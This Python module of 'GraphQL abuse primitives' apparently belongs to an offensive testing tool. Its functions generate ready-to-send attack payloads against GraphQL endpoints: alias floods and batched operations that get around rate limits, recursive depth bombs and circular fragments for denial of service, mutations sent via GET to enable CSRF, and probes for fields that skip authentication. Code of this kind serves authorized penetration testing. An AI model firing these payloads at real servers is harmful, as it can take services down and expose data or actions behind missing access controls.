"""GraphQL abuse primitives.

Every function here returns a request payload ready to POST at the
target endpoint. The orchestrator handles sending and scoring.
"""
from __future__ import annotations

from typing import Any


def alias_flood(field_name: str, arg_string: str, aliases: int = 100) -> str:
    """Build a mutation with N aliases of the same field.

    Bypasses per-request rate limits because it counts as one HTTP
    request but performs N side-effect operations.
    """
    lines = []
    for i in range(aliases):
        lines.append(f"  a{i}: {field_name}({arg_string}) {{ __typename }}")
    inner = "\n".join(lines)
    return f"mutation SiphonAliasFlood {{\n{inner}\n}}"


def json_batch(operations: list[dict]) -> list[dict]:
    """JSON array batching: many GraphQL servers accept an array of
    operations in a single POST. Same rate-limit-bypass effect."""
    return operations


def depth_bomb(fragment_name: str, depth: int = 20,
               field_name: str = "children") -> str:
    """Recursive fragment query for DoS surface measurement.

    Some servers accept arbitrarily deep queries and blow their stack
    or exhaust connections. depth=20 is a probe; depth=50+ is a live-fire
    payload (use with authorization only).
    """
    inner = "{ id }"
    for _ in range(depth):
        inner = f"{{ id {field_name} {inner} }}"
    return f"query SiphonDepthBomb {inner}"


def circular_fragment() -> str:
    """A query with fragment cycles. Well-behaved servers reject at parse
    time; broken ones loop until the request dies."""
    return (
        "query SiphonCircular {\n"
        "  __typename\n"
        "  ...A\n"
        "}\n"
        "fragment A on Query { ...B }\n"
        "fragment B on Query { ...A }\n"
    )


def csrf_probe(field_name: str, arg_string: str) -> dict:
    """Serialize a mutation into GET-style query params. If the server
    accepts mutations via GET, CSRF via <img src=...> becomes trivial.

    Returns a dict with a 'query' param for a GET request.
    """
    return {"query": f"mutation {{ {field_name}({arg_string}) {{ __typename }} }}"}


def unauth_probe(field_name: str, arg_string: str, mutation: bool = True) -> str:
    """A minimal query that should require auth. Sent without an Authorization
    header — if it returns a non-null 'data' field, the field skipped auth."""
    kw = "mutation" if mutation else "query"
    return f"{kw} SiphonUnauth {{ {field_name}({arg_string}) {{ __typename }} }}"


def field_auth_diff_queries(root_type: str, field_names: list[str]) -> list[tuple[str, str]]:
    """For each field, produce (name, individual_query). Compare responses
    with and without auth to identify fields that skip authorization."""
    kw = "mutation" if root_type.lower().startswith("mutation") else "query"
    out: list[tuple[str, str]] = []
    for n in field_names:
        q = f"{kw} SiphonFieldAuth_{n} {{ {n} }}"
        out.append((n, q))
    return out


def cost_estimate(query: str) -> int:
    """Cheap cost heuristic: count field-open braces + nesting depth ** 2.

    Real cost analyzers walk the AST and multiply list-returning fields
    by declared limits. For a probe, this rough number is sufficient to
    flag DoS surface.
    """
    depth = 0
    max_depth = 0
    fields = 0
    for ch in query:
        if ch == "{":
            depth += 1
            max_depth = max(max_depth, depth)
        elif ch == "}":
            depth -= 1
        elif ch.isalpha():
            # crude field counter — one per letter start after whitespace/braces
            pass
    # count identifiers roughly
    tokens = [t for t in query.replace("(", " ").replace(")", " ").split()
              if t and t[0].isalpha() and t not in ("query", "mutation", "on", "fragment")]
    fields = len(tokens)
    return fields + max_depth * max_depth * 4
